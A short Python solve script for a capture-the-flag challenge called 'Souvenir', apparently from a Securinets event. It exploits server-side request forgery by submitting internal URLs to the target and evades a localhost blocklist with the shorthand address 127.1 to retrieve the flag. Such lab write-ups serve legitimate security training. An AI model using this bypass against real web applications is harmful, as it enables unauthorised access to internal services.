#!/usr/bin/env python3
"""Challenge 2 — Souvenir (SSRF). Usage: python solve.py http://host:port"""
import re
import sys
import urllib.parse
import urllib.request

URL = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8080"


def fetch(target):
    data = urllib.parse.urlencode({"url": target}).encode()
    with urllib.request.urlopen(URL, data=data, timeout=10) as r:
        return r.read().decode()


# The filter blocks the literal 127.0.0.1 / localhost, but 127.1 is the same host.
for target in ["http://127.0.0.1:8081/flag", "http://127.1:8081/flag"]:
    html = fetch(target)
    m = re.search(r"Securinets\{[^}]+\}", html)
    status = m.group(0) if m else ("BLOCKED" if "not allowed" in html else "no flag")
    print(f"{target:34} -> {status}")
